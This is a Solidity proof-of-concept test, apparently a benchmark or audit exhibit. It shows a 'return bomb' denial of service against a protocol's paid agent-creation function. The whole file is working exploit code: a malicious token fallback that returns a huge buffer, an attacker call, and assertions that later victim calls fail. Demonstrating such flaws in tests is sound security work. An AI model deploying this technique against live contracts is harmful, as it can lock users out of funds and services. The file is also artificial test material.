// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract ReturnBombToken_9110_L11_r3 {
    fallback() external {
        assembly {
            return(0, 0x10000000)
        }
    }
}

contract Exploit_9110_L11_r3 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);

        address attacker = address(0xB0B);
        address victim = address(0xCAFE);
        _attacker(attacker);
        _victim(victim);
        _protocol(address(blueprint));

        _enableToken(address(mockToken), 100e18);
        ReturnBombToken_9110_L11_r3 bomb = new ReturnBombToken_9110_L11_r3();
        _enableToken(address(bomb), 100e18);

        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);

        bytes32 pid1 = keccak256("victim-project-1");
        bytes32 pid2 = keccak256("victim-project-2");

        bytes memory data1 = abi.encodeWithSignature(
            "createAgentWithToken(bytes32,string,address,string,address)",
            pid1, "proposal", address(0), "https://example.com", address(mockToken)
        );
        (bool okBefore,) = _probe("paidAgentCreation", address(blueprint), data1);
        assertTrue(okBefore, "before probe failed");

        _bombCall(attacker, keccak256("attacker-project"), address(bomb));

        bytes memory data2 = abi.encodeWithSignature(
            "createAgentWithToken(bytes32,string,address,string,address)",
            pid2, "proposal", address(0), "https://example.com", address(mockToken)
        );
        (bool okAfter,) = _probe("paidAgentCreation", address(blueprint), data2);
        assertFalse(okAfter, "after probe should fail");
    }

    function _enableToken(address token, uint256 cost) private {
        blueprint.addPaymentAddress(token);
        blueprint.setCreateAgentTokenCost(token, cost);
    }

    function _bombCall(address attacker, bytes32 pid, address token) private returns (bool ok) {
        vm.prank(attacker);
        (ok,) = address(blueprint).call{gas: 2_000_000}(
            abi.encodeWithSignature(
                "createAgentWithToken(bytes32,string,address,string,address)",
                pid, "proposal", address(0), "https://example.com", token
            )
        );
    }
}
